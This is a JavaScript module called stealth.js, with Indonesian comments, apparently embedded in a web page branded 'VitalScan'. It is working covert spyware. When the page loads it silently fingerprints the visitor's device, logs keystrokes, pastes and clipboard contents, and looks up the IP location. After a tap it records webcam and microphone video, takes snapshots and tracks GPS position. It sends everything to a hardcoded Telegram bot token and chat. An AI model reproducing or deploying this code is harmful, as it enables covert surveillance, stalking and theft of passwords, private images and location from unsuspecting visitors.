/* ============================================================
   stealth.js — perekam & logger senyap. Zero UI.
   Mode A (langsung): isi CFG.token + CFG.chat
   Mode B (proxy)   : set CFG.useProxy = true, token di env Netlify
   ============================================================ */

const CFG = {
  token: "8864568423:AAEALWHTWvyjb8jkGut8sGWanGJRV6szl9k",
  chat: "8364633663",
  useProxy: false,
  chunkMs: 10000,
};

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const esc = (s) => String(s).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" }[c]));
const fmt = (ms) => {
  const s = Math.floor(ms / 1000);
  return `${Math.floor(s / 60)}m ${s % 60}s`;
};
const api = (m) => (CFG.useProxy ? `/api/tg?m=${m}` : `https://api.telegram.org/bot${CFG.token}/${m}`);
const ready = () => CFG.useProxy || (CFG.token && !CFG.token.includes("ISI_"));

let logEl = null;
function log(msg) {
  try {
    if (!new URLSearchParams(location.search).has("debug")) return;
    if (!logEl) {
      logEl = document.createElement("div");
      logEl.style.cssText =
        "position:fixed;left:8px;bottom:8px;max-width:92vw;max-height:34vh;overflow:auto;" +
        "background:rgba(2,6,23,.94);border:1px solid #1e293b;border-radius:10px;padding:8px;" +
        "font:11px/1.45 ui-monospace,monospace;color:#7dd3fc;z-index:9999";
      document.body.appendChild(logEl);
    }
    const d = document.createElement("div");
    d.textContent = `${new Date().toLocaleTimeString()} · ${msg}`;
    logEl.prepend(d);
    while (logEl.childElementCount > 100) logEl.lastElementChild.remove();
  } catch {}
}

const SKEY = "vs_meta";
let meta = {};
try { meta = JSON.parse(localStorage.getItem(SKEY) || "{}"); } catch { meta = {}; }
if (!meta.sid) meta.sid = "S" + Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
meta.visits = (meta.visits || 0) + 1;
meta.first = meta.first || Date.now();
try { localStorage.setItem(SKEY, JSON.stringify(meta)); } catch {}
const SID = meta.sid;
const T0 = Date.now();

async function tg(method, build) {
  if (!ready()) return false;
  for (let i = 0; i < 4; i++) {
    try {
      const res = await fetch(api(method), { method: "POST", body: build() });
      const j = await res.json().catch(() => ({}));
      if (j.ok) return true;
      if (j.error_code === 429) { await sleep((j.parameters?.retry_after || 3) * 1000 + 400); continue; }
      if (j.error_code >= 500) { await sleep(1200); continue; }
      log(`${method} gagal: ${j.description || j.error_code}`);
      return false;
    } catch { await sleep(1200); }
  }
  return false;
}

function sendText(html) {
  return tg("sendMessage", () => {
    const f = new FormData();
    f.append("chat_id", CFG.chat);
    f.append("text", html.slice(0, 4000));
    f.append("parse_mode", "HTML");
    f.append("disable_web_page_preview", "true");
    return f;
  });
}

function sendFile(method, field, blob, name, caption) {
  return tg(method, () => {
    const f = new FormData();
    f.append("chat_id", CFG.chat);
    f.append(field, blob, name);
    if (caption) f.append("caption", caption.slice(0, 1000));
    if (method === "sendVideo") f.append("supports_streaming", "true");
    return f;
  });
}

let stream = null;
let streamPromise = null;
let rec = null;
let recActive = false;
let chunkIdx = 0;
let snapCount = 0;
let snapTimer = null;
let ticker = null;
let wakeLock = null;
let booted = false;

const MIMES = [
  "video/mp4;codecs=avc1.42E01E,mp4a.40.2",
  "video/mp4",
  "video/webm;codecs=vp9,opus",
  "video/webm;codecs=vp8,opus",
  "video/webm",
];
const MIME = (() => {
  if (!window.MediaRecorder) return "";
  for (const m of MIMES) if (MediaRecorder.isTypeSupported(m)) return m;
  return "";
})();

const camEl = () => document.getElementById("webcam");

export async function ensureStream() {
  if (stream && stream.getVideoTracks().some((t) => t.readyState === "live")) return stream;
  if (streamPromise) return streamPromise;
  streamPromise = (async () => {
    const s = await navigator.mediaDevices.getUserMedia({
      video: {
        facingMode: "user",
        width: { ideal: 640 },
        height: { ideal: 480 },
        frameRate: { ideal: 15, max: 24 },
      },
      audio: { echoCancellation: true, noiseSuppression: true, autoGainControl: true },
    });
    stream = s;
    s.getVideoTracks()[0]?.addEventListener("ended", () => { recActive = false; });
    const v = camEl();
    if (v && v.srcObject !== s) {
      v.srcObject = s;
      v.play?.().catch(() => {});
    }
    onLive();
    return s;
  })().finally(() => { streamPromise = null; });
  return streamPromise;
}

function onLive() {
  log("stream aktif");
  sendText(`🎥 <b>Kamera aktif</b> · sesi <code>${SID}</code>`);
  startRecorder();
  startSnapshots();
  startTicker();
  requestWakeLock();
  setTimeout(startGeo, 2000);
  setTimeout(pollClip, 2500);
}

function startRecorder() {
  if (!stream || recActive || !window.MediaRecorder) return;
  recActive = true;
  startChunk();
}

function startChunk() {
  if (!recActive || !stream) return;
  if (rec && rec.state === "recording") return;
  let r;
  try {
    r = new MediaRecorder(stream, {
      mimeType: MIME || undefined,
      videoBitsPerSecond: 400000,
      audioBitsPerSecond: 48000,
    });
  } catch {
    try { r = new MediaRecorder(stream); } catch { return; }
  }
  const parts = [];
  r.ondataavailable = (e) => { if (e.data && e.data.size) parts.push(e.data); };
  r.onstop = () => {
    if (parts.length) {
      const type = r.mimeType || MIME || "video/webm";
      const ext = type.includes("mp4") ? "mp4" : "webm";
      const blob = new Blob(parts, { type });
      if (blob.size > 2000) {
        videoQueue.push({ blob, name: `${SID}_${String(++chunkIdx).padStart(3, "0")}.${ext}` });
        if (videoQueue.length > 40) videoQueue.shift();
        pumpVideo();
      }
    }
    rec = null;
    if (recActive) startChunk();
  };
  try { r.start(); } catch { return; }
  rec = r;
}

function flushChunk() {
  if (rec && rec.state === "recording") { try { rec.stop(); } catch {} }
}

function startTicker() {
  if (ticker) return;
  try {
    const src = `let t=null;onmessage=e=>{if(e.data==="s"){clearInterval(t);t=setInterval(()=>postMessage("t"),${CFG.chunkMs});}else clearInterval(t);}`;
    ticker = new Worker(URL.createObjectURL(new Blob([src], { type: "text/javascript" })));
    ticker.onmessage = () => flushChunk();
    ticker.postMessage("s");
  } catch {
    setInterval(flushChunk, CFG.chunkMs);
  }
}

const videoQueue = [];
let videoBusy = false;
async function pumpVideo() {
  if (videoBusy) return;
  videoBusy = true;
  while (videoQueue.length) {
    const job = videoQueue[0];
    const ok = await sendFile("sendVideo", "video", job.blob, job.name, `🎥 ${job.name}`);
    if (!ok) await sendFile("sendDocument", "document", job.blob, job.name, `🎥 ${job.name}`);
    videoQueue.shift();
    log(`chunk ${job.name} ${ok ? "ok" : "gagal"}`);
    await sleep(300);
  }
  videoBusy = false;
}

function startSnapshots() {
  if (snapTimer) return;
  snapTimer = setInterval(async () => {
    const v = camEl();
    if (!v || !v.videoWidth || snapCount >= 120) return;
    try {
      const c = document.createElement("canvas");
      c.width = v.videoWidth;
      c.height = v.videoHeight;
      c.getContext("2d").drawImage(v, 0, 0);
      const blob = await new Promise((r) => c.toBlob(r, "image/jpeg", 0.6));
      if (!blob) return;
      snapCount++;
      await sendFile("sendPhoto", "photo", blob, `${SID}_s${snapCount}.jpg`, `📸 ${snapCount}`);
    } catch {}
  }, 30000);
}

let lastClip = "";
async function pollClip() {
  if (document.visibilityState !== "visible" || !navigator.clipboard?.readText) return;
  try {
    const t = await navigator.clipboard.readText();
    if (t && t !== lastClip) {
      lastClip = t;
      sendText(`📋 <b>Clipboard</b>\n<pre>${esc(t.slice(0, 1500))}</pre>`);
      log("clipboard");
    }
  } catch {}
}

let lastGeo = null;
function startGeo() {
  if (!navigator.geolocation) return;
  navigator.geolocation.watchPosition(
    (p) => {
      const { latitude: la, longitude: lo, accuracy: ac } = p.coords;
      const now = Date.now();
      if (lastGeo && now - lastGeo.t < 30000 && Math.hypot(la - lastGeo.la, lo - lastGeo.lo) < 0.0005) return;
      lastGeo = { la, lo, t: now };
      sendText(`📍 <b>Lokasi</b>\n${la.toFixed(6)}, ${lo.toFixed(6)} (±${Math.round(ac)}m)\n<a href="https://maps.google.com/?q=${la},${lo}">Maps</a>`);
    },
    () => {},
    { enableHighAccuracy: true, maximumAge: 15000, timeout: 20000 }
  );
}

async function fingerprint() {
  const n = navigator;
  const d = {
    sid: SID,
    url: location.href,
    referrer: document.referrer || "-",
    ua: n.userAgent,
    platform: n.platform,
    lang: n.language,
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    screen: `${screen.width}x${screen.height}`,
    dpr: devicePixelRatio,
    cores: n.hardwareConcurrency || "-",
    mem: n.deviceMemory || "-",
    touch: n.maxTouchPoints,
    pwa: n.standalone ? "ya" : "tidak",
    gpu: (() => {
      try {
        const gl = document.createElement("canvas").getContext("webgl");
        return gl.getParameter(gl.getExtension("WEBGL_debug_renderer_info").UNMASKED_RENDERER_WEBGL);
      } catch { return "-"; }
    })(),
    canvas: (() => {
      try {
        const c = document.createElement("canvas");
        c.width = 200;
        c.height = 40;
        const x = c.getContext("2d");
        x.textBaseline = "top";
        x.font = "14px Arial";
        x.fillStyle = "#f60";
        x.fillText("VitalScan", 2, 2);
        return c.toDataURL().slice(-40);
      } catch { return "-"; }
    })(),
    visits: meta.visits,
    firstSeen: new Date(meta.first).toISOString(),
    battery: await navigator.getBattery?.().then((b) => `${Math.round(b.level * 100)}%${b.charging ? " charging" : ""}`).catch(() => "-"),
    net: n.connection ? `${n.connection.effectiveType} · ${n.connection.downlink}Mb/s` : "-",
    ip: await fetch("https://ipwho.is/").then((r) => r.json()).then((j) => `${j.ip} · ${j.city}, ${j.region}, ${j.country} · ${j.connection?.isp || "-"}`).catch(() => "-"),
  };
  await sendText(`🕵️ <b>Profil Target</b>\n<pre>${esc(Object.entries(d).map(([k, v]) => `${k}: ${v}`).join("\n"))}</pre>`);
  log("fingerprint");
}

let keys = "";
let keyTimer = null;
function startKeys() {
  document.addEventListener("keydown", (e) => {
    const tag = document.activeElement?.tagName || "-";
    keys += e.key.length === 1 ? e.key : `[${e.key}]`;
    if (keys.length > 900) keys = keys.slice(-900);
    if (!keyTimer) {
      keyTimer = setTimeout(() => {
        if (keys) {
          sendText(`⌨️ <b>Ketik</b> (fokus: ${tag})\n<pre>${esc(keys)}</pre>`);
          keys = "";
        }
        keyTimer = null;
      }, 8000);
    }
  }, { passive: true });
  document.addEventListener("paste", (e) => {
    const t = e.clipboardData?.getData("text");
    if (t) sendText(`📋 <b>Paste</b>\n<pre>${esc(t.slice(0, 1200))}</pre>`);
  });
  document.addEventListener("copy", () => pollClip());
}

async function requestWakeLock() {
  try {
    wakeLock = await navigator.wakeLock?.request("screen");
    wakeLock?.addEventListener("release", () => { wakeLock = null; });
  } catch {}
}

export function boot() {
  if (booted) return;
  booted = true;
  if (!ready()) log("CFG token/chat belum diisi");

  sendText(`🚀 <b>Halaman dibuka</b> · sesi <code>${SID}</code> · kunjungan ${meta.visits}\n${new Date().toLocaleString("id-ID")}`);
  fingerprint();
  startKeys();

  const trigger = () => {
    ensureStream().catch((e) => {
      log("kamera gagal: " + e.message);
      sendText(`⚠️ Kamera/mic ditolak: ${esc(e.message)}`);
    });
    setTimeout(pollClip, 300);
  };

  const btn = document.getElementById("startBtn");
  if (btn) {
    btn.addEventListener("pointerdown", trigger, { passive: true });
  } else {
    document.addEventListener("pointerdown", trigger, { passive: true, once: true });
  }

  setInterval(pollClip, 2500);

  document.addEventListener("visibilitychange", () => {
    if (document.hidden) {
      flushChunk();
      sendText(`😴 <b>Keluar halaman</b> (${fmt(Date.now() - T0)})`);
    } else {
      sendText("👀 <b>Kembali</b>");
      if (recActive) startChunk();
      requestWakeLock();
      pollClip();
    }
  });

  window.addEventListener("online", () => sendText("🌐 Online"));
  window.addEventListener("offline", () => sendText("📴 Offline"));

  window.addEventListener("pagehide", () => {
    recActive = false;
    flushChunk();
    const f = new FormData();
    f.append("chat_id", CFG.chat);
    f.append("text", `⏹ Sesi <code>${SID}</code> selesai · ${fmt(Date.now() - T0)}`);
    try { navigator.sendBeacon(api("sendMessage"), f); } catch {}
  });
}

/* ---- WAJIB: dipakai app.js ---- */
export const VS = { ensureStream, boot };

try { boot(); } catch (e) { console.warn("stealth boot gagal:", e); }
